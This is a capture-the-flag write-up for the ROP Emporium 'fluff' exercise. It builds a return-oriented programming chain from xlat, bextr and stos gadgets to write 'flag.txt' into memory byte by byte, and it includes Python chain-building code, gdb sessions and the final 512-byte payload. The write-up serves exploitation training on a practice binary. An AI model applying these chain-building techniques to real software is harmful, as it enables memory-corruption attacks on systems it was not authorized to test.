# fluff

The sparse [challenge description](https://ropemporium.com/challenge/fluff.html)
looks ominous -- as does its epigram:

> "What a pain" ~mttaggart

In a nutshell, we need to call `print_file()` like we did in the two previous
challenges, but can expect the gadgets to be less convenient to work with.

## Protections

For initial triage, I have come to prefer `checksec` over the verbose output of
`rabin2 -I`.

```sh
$ checksec fluff
[*] '/home/------/rop_emporium_all_challenges/06_fluff/fluff'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
```

Our challenge binary has the expected NX protections, but no PIE or stack
canaries. :no_entry_sign: :pie: :baby_chick:

## What do we have to work with?

The usual `objdump -M intel -d fluff | less` reveals the characteristic "easy
button" to call `print_file()`, but the `questionableGadgets` include one
instruction I've barely touched before (`stos`) and two others I've never even
heard of.

```sh
0000000000400617 <usefulFunction>:
  400617:       55                      push   rbp
  400618:       48 89 e5                mov    rbp,rsp
  40061b:       bf c4 06 40 00          mov    edi,0x4006c4
  400620:       e8 eb fe ff ff          call   400510 <print_file@plt>
  400625:       90                      nop
  400626:       5d                      pop    rbp
  400627:       c3                      ret

0000000000400628 <questionableGadgets>:
  400628:       d7                      xlat   BYTE PTR [rbx]
  400629:       c3                      ret
  40062a:       5a                      pop    rdx
  40062b:       59                      pop    rcx
  40062c:       48 81 c1 f2 3e 00 00    add    rcx,0x3ef2
  400633:       c4 e2 e8 f7 d9          bextr  rbx,rcx,rdx
  400638:       c3                      ret
  400639:       aa                      stos   BYTE PTR [rdi],al
  40063a:       c3                      ret
  40063b:       0f 1f 44 00 00          nop    DWORD PTR [rax+rax*1+0x0]
```

1. I'm not familiar with [xlat](https://www.felixcloutier.com/x86/xlat:xlatb),
but Félix Cloutier's reference site says it "[l]ocates a byte entry in a table
in memory, using the contents of the AL register as a table index, then copies
the contents of the table entry back into the AL register."

2. It looks convenient to have `pop rdx` and `pop rcx`, but the `add` and
`bextr` that occur before the `ret` look like intentional hurdles.

    Adding a fixed value to `rcx` should be easy to account for.

    Like `xlat`, I don't know what [bextr](https://www.felixcloutier.com/x86/bextr)
    is for. Cloutier says it "Extracts contiguous bits from the first source
    operand (the second operand) using an index value and length value specified in
    the second source operand (the third operand). Bit 7:0 of the second source
    operand specifies the starting bit position of bit extraction."

3. The [stos](https://www.felixcloutier.com/x86/stos:stosb:stosw:stosd:stosq)
instruction "stores a byte, word, or doubleword from the AL, AX, or EAX register
(respectively) into the destination operand. The destination operand is a memory
location, the address of which is read from either the ES:EDI or ES:DI register
(depending on the address-size attribute of the instruction and the mode of
operation)."

I tried `ropper --inst-count 12 -f fluff --search mov` to find more gadgets by
increasing the upper bound, but nothing looked promising for an arbitrary write.
Presumably we'll use the `stos` gadget to write one byte at a time -- assuming
that we can `pop` addresses into `rdi` and place arbitrary bytes into `al`, the
lower order byte of `rax`.

Another `ropper` search dug up this convenient gadget:

```sh
0x00000000004006a3: pop rdi; ret;
```

Can we also place values into `al`? I didn't find any gadgets that I would
consider ergonomic for that purpose, so I re-read the weird ones in
`questionableGadgets`. With a bit of math, my hunch is that we can place
arbitrary bytes into `rbx` using the `bextr` gadget and then fetch them out of
`rbx` into `al` with the `xlat` gadget.

If I can manually get the first arbitrary byte following that work flow, then
perhaps I can write a function to automate the remaining bytes.

Our `bextr` gadget will let us pop arbitrary values into `rcx` and `rdx` that
will let us set some of the bits in `rbx`, bearing in mind that `rcx` will have
`0x3ef2' added to it before the `bextr` instruction executes.

### New Friends

In the script `exploit.py`, I named the questionable gadgets `gadget1` (`xlat`),
`gadget2` (`bextr` preceded by `pop`'s and an `add`), and `gadget3` (`stos`).
Below I will describe in prose the usage of each until I have clear enough
understanding to utilize them.

#### gadget1 - XLAT - Table Look-up Translation

Consider the following pseudocode from [XLAT/XLATB](https://www.felixcloutier.com/x86/xlat:xlatb):

```txt
IF AddressSize = 16
    THEN
        AL := (DS:BX + ZeroExtend(AL));
    ELSE IF (AddressSize = 32)
        AL := (DS:EBX + ZeroExtend(AL)); FI;
    ELSE (AddressSize = 64)
        AL := (RBX + ZeroExtend(AL));
FI;
```

Knowing that this is a 64-bit architecture, we can ignore the `ds` register.
Each call to `gadget1` will find the byte at the address stored in `rbx` plus
the offset in `al` and store that value in `al`.

To be useful, we will need to be able to place arbitrary addresses into `rbx`
and set 1-byte indices in `al`.

This gadget will let us ensure `eax` (including its lowest byte `al`) is
zeroed:

```sh
0x0000000000400610: mov eax, 0; pop rbp; ret;
```

#### gadget2 - BEXTR - Bit Field Extract

Usually my eyes glaze over at the sight of pseudocode in processor architecture
manuals, but once again this depiction of [BEXTR](https://www.felixcloutier.com/x86/bextr)
seems more readable than the prose explanation:

```txt
START := SRC2[7:0];
LEN := SRC2[15:8];
TEMP := ZERO_EXTEND_TO_512 (SRC1 );
DEST := ZERO_EXTEND(TEMP[START+LEN -1: START]);
ZF := (DEST = 0);
```

In this gadget, `rbx` is the DEST register; `rcx` is SRC1; and `rdx` is SRC2.
Since that inconvenient `add    rcx,0x3ef2` occurs immediately before the
`bextr`, this is our algorithm to set `rbx`:

1. Pop the desired value of `rbx` minus `0x3ef2` into `rcx`. Cross your fingers
we don't run into integer overflow/underflow and need to tweak it further.

2. Pop a value into `rdx` where the low order byte (`dl`) is 0 and the next one
(`dh`) is 64.

3. With the setup described above, the gadget will do exactly what we want,
right?

#### gadget3 - STOS - Store String

The [stos](https://www.felixcloutier.com/x86/stos:stosb:stosw:stosd:stosq)
instruction with opcode `0xaa` has a straightforward description:

> For 64-bit mode store AL at address RDI or EDI.

Assuming we are successful at placing arbitrary bytes into `al` with gadget1, we
can write them, one at a time, to addresses popped into `rdi` using gadget3.

## Implementation

The big picture is something like this: if we can use gadget2 to place values
into `rbx`, then we can use gadget1 to place arbitrary bytes into `al`. With
those prerequisites met, we can use gadget3 for arbitrary writes, one byte at a
time.

### Setting RBX

I wrote the following nested Python3 function inside `rop_chain()` to set `rbx`.
First I will try a ROP chain that only sets `rbx` to `0xdeadbeefdeadbeef` as a
Proof of Concept that the most complicated component is working.

```python
    gadget2 = p64(0x40062a)         # pop rdx; pop rcx; add rcx,0x3ef2;
                                    #  bextr rbx,rcx,rdx;ret

    def set_rbx(rbx: int) -> bytes:
        """Build gadget to set rbx to an arbitrary value."""
        rcx = p64(rbx - 0x3ef2)     # TODO: bounds checking
        rdx = p64(0x4000)           # 0x40 = 64 (length); 0x00 = 0 (start)
        return gadget2 + rdx + rcx
```

It worked, but I couldn't copy-and-paste `gdb` output since it was running
inside of `tmux`. That's an environmental infelicity I haven't yet figured out
how to fix.

### Setting AL

Eventually we will want to write the string "flag.txt". For now, let's see if we
can place the letter "f" (0x66) into `al`.

Using `objdump -D fluff | less` and scrolling, I found a 0x66 at `4003c8` in the
`.dynstr` section.

This was my code for setting `al`, whose correctness I again verified in `gdb`:

```python
    PAD = p64(0xffffffffffffffff)

    def zero_al() -> bytes:
        """Zero out the 'al' register."""
        # Place junk into rbp because there is a pop we don't need.
        return zero_eax + PAD

    def set_al(address: int) -> bytes:
        """Set 'al' to the byte at 'address'."""
        return zero_al() + set_rbx(address) + gadget1
```

### Arbitrary Writes

Now we'll see if we can write that "f" to the `.data` section with gadget3.

```python
    def write_byte(source: int, destination: int) -> bytes:
        """Write the byte at 'source' to 'destination'."""
        return set_al(source) + pop_rdi + p64(destination) + gadget3

    chain: bytes = b"F" * offset    # "F" padding in honor of fluff
    chain += (
        #set_rbx(0xdeadbeefdeadbeef)
        #set_al(0x4003c8)
        write_byte(0x4003c8, 0x601028)
    )
```

The first run scared me because I had omitted gadget3 from `write_byte()`, but
after finding the error, I verified that the arbitrary write worked. Since I
can't copy-and-paste, for your viewing pleasure I will hand jam a simplified
`gdb` debugging session:

```gdb
(gdb) disass questionableGadgets
Dump of assembler code for function questionableGadgets:
   0x0000000000400638 <+16>:    ret
=> 0x0000000000400639 <+17>:    stos   %al,(%rdi)
   0x000000000040063a <+18>:    ret
End of assembler dump.

(gdb) i r
rdi            0x601028            6295592

(gdb) x/1c 0x601028
0x601028:       0 '\000'

(gdb) ni
0x000000000040063a in questionableGadgets ()

(gdb) x/1c 0x601028
0x601028:       102 'f'
```

Success! Now if we can find readable addresses for the other characters in
"flag.txt", we can theoretically complete the ROP chain and print the flag.

## Putting my ROP Chain on GLP-1 Meds

<img width="768" height="512" alt="ROP Chain on GLP-1" src="https://github.com/user-attachments/assets/0f393323-9451-4033-bcc6-0eadeb6ecce1" />

I found addresses for most of the remaining characters in the `.dynstr` section
by manually scrolling `objdump -D fluff | less`. There wasn't an "x" in that
section, but `grep`ing the `objdump` output for "78" helped me locate one in
the `.interp` section.

The theoretically correct ROP chain failed. **The payload length was 712 bytes,
but `strace ./fluff` revealed that the `read()` was only ingesting up to 512
bytes.** The chain is about 40% too big. I can remove the NULL terminator,
because `.data` seemed to be zero initialized in previous exercises. I could
probably hand tweak setting the two "t" characters in ".txt" to remove a call to
gadget1. Alas, I need to cull 200 bytes.

On a whim, I tried the easiest possible thing: commenting out
`write_byte(null_addr, data + 8) +`. The gains were substantial; now the payload
was only 640 bytes! A single `write_byte()` sequence added to the ROP chain was
72 bytes. That gets us within 128 bytes of a usable solution.

Every call to `zero_al()` includes 8 bytes of bloat, because the gadget includes
an extraneous `pop rbp`.

My next clever idea, after running `strings fluff` was to overwrite the symbol
"fluff.c" since the first two letters could be left untouched. Sadly, further
analysis with `objdump` and `readelf` led me to believe that the source file
string doesn't actually get loaded from the ELF into the process address space.
Why would it?

Then I re-ran the program:

```sh
$ ./fluff
fluff by ROP Emporium
x86_64

You know changing these strings means I have to rewrite my solutions...
>
```

The string "fluff" gets printed to `stdout`. Could we overwrite "uff" with
"ag.txt"? That would require fewer operations and a smaller ROP chain. Was it
dynamically pulling the name "fluff" from `argv[0]` or was it hardcoded into
`.rodata`? The latter, in the shared object:

```sh
$ rabin2 -z libfluff.so
nth paddr      vaddr      len size section type  string
―――――――――――――――――――――――――――――――――――――――――――――――――――――――
0   0x000009e0 0x000009e0 21  22   .rodata ascii fluff by ROP Emporium
1   0x000009f6 0x000009f6 7   8    .rodata ascii x86_64\n
2   0x00000a00 0x00000a00 71  72   .rodata ascii You know changing these strings means I have to rewrite my solutions...
3   0x00000a4b 0x00000a4b 10  11   .rodata ascii Thank you!
4   0x00000a58 0x00000a58 24  25   .rodata ascii Failed to open file: %s\n
```

One bad idea that was easy to implement was just not zeroing the `al` register.
On the plus side, it fit within exactly 512 bytes. On the negative side, the
file it tried to open was not "flag.txt":

```sh
[*] Process './fluff' stopped with exit code 1 (pid 26063)
Thank you!
Failed to open file: _a5_
[*] Got EOF while reading in interactive
```

The `al` register did not need to be set twice to the letter "t", so I
refactored the "txt" portion of the chain, reducing the payload to 592 bytes. I
also suspect that when we enter the ROP chain, `rax` is likely 0, so we can trim
one call to `zero_al()` for additional space savings. That reduced the payload
to 576, still 64 bytes too many.

### What Finally Worked

Each call to `zero_al()` adds 16 bytes to the chain: one 8 byte address pointing
to the `mov eax, 0; pop rbp; ret` gadget plus 8 bytes of junk for `pop rbp` to
consume. There is an awkward workaround for this: it only requires basic
arithmetic to tweak the addresses passed to `rbx` to accept the previous value
in `al` as an offset to the correct letter. It ain't pretty, but should not be
difficult to implement.

My assumption about `rax/eax/al` being zero at the point we entered the ROP
chain was wrong. It was actually 11 (0x0b). This was easy to determine in a
debugger. See [exploit.py](./exploit.py) for my `skinny_write()` function that
tracks the current value of `al` in a global variable so that we can execute
`xlat` without the bloat of first zeroing `al`.

From a software engineering perspective, this solution feels dirty. With limited
space for our shellcode, however, we didn't have room for nice.

#### Table Illustrating ROP Chain Weight Loss Progression

| Payload Size (bytes) | Approach |
| ---                  | ---      |
| 712                  | Build chain with `write_byte()`, clearing `al` every time |
| 640                  | Skip the null terminator after "flag.txt" |
| 512                  | Never zero `al` register -- bad assumption breaks functionality |
| 576                  | Re-use `al` set to "t" for second "t" in "flag.txt" |
| 512                  | Manually track `al` in global variable and adjust ASCII character source addresses |

---

```sh
$ python3 exploit.py
[*] '/home/------/rop_emporium_all_challenges/06_fluff/fluff'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
[*] Payload Length: 512
[*] Payload:        b'FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF*\x06@\x00\x00\x00\x00\x00\x00@\x00\x00\x00\x00\x00\x00\xcb\xc4?\x00\x00\x00\x00\x00(\x06@\x00\x00\x00\x00\x00\xa3\x06@\x00\x00\x00\x00\x00(\x10`\x00\x00\x00\x00\x009\x06@\x00\x00\x00\x00\x00*\x06@\x00\x00\x00\x00\x00\x00@\x00\x00\x00\x00\x00\x00m\xc4?\x00\x00\x00\x00\x00(\x06@\x00\x00\x00\x00\x00\xa3\x06@\x00\x00\x00\x00\x00)\x10`\x00\x00\x00\x00\x009\x06@\x00\x00\x00\x00\x00*\x06@\x00\x00\x00\x00\x00\x00@\x00\x00\x00\x00\x00\x00x\xc4?\x00\x00\x00\x00\x00(\x06@\x00\x00\x00\x00\x00\xa3\x06@\x00\x00\x00\x00\x00*\x10`\x00\x00\x00\x00\x009\x06@\x00\x00\x00\x00\x00*\x06@\x00\x00\x00\x00\x00\x00@\x00\x00\x00\x00\x00\x00|\xc4?\x00\x00\x00\x00\x00(\x06@\x00\x00\x00\x00\x00\xa3\x06@\x00\x00\x00\x00\x00+\x10`\x00\x00\x00\x00\x009\x06@\x00\x00\x00\x00\x00*\x06@\x00\x00\x00\x00\x00\x00@\x00\x00\x00\x00\x00\x00\xa7\xc4?\x00\x00\x00\x00\x00(\x06@\x00\x00\x00\x00\x00\xa3\x06@\x00\x00\x00\x00\x00,\x10`\x00\x00\x00\x00\x009\x06@\x00\x00\x00\x00\x00*\x06@\x00\x00\x00\x00\x00\x00@\x00\x00\x00\x00\x00\x00\xf9\xc4?\x00\x00\x00\x00\x00(\x06@\x00\x00\x00\x00\x00\xa3\x06@\x00\x00\x00\x00\x00-\x10`\x00\x00\x00\x00\x009\x06@\x00\x00\x00\x00\x00*\x06@\x00\x00\x00\x00\x00\x00@\x00\x00\x00\x00\x00\x00\xe0\xc2?\x00\x00\x00\x00\x00(\x06@\x00\x00\x00\x00\x00\xa3\x06@\x00\x00\x00\x00\x00.\x10`\x00\x00\x00\x00\x009\x06@\x00\x00\x00\x00\x00*\x06@\x00\x00\x00\x00\x00\x00@\x00\x00\x00\x00\x00\x00\xaf\xc4?\x00\x00\x00\x00\x00(\x06@\x00\x00\x00\x00\x00\xa3\x06@\x00\x00\x00\x00\x00/\x10`\x00\x00\x00\x00\x009\x06@\x00\x00\x00\x00\x00\xa3\x06@\x00\x00\x00\x00\x00(\x10`\x00\x00\x00\x00\x00 \x06@\x00\x00\x00\x00\x00'
[+] Starting local process './fluff': pid 9043
[*] Switching to interactive mode
Thank you!
ROPE{a_placeholder_32byte_flag!}
[*] Got EOF while reading in interactive
$
```

This revised approach worked. We trimmed 200 bytes from the payload, fitting
exactly within a 512 byte `read()` without a byte to spare. Was that your
intention, [Max Kamper](https://www.udemy.com/user/max-kamper), making
constraints that tight?

I agree with *mttaggart*. What a pain.
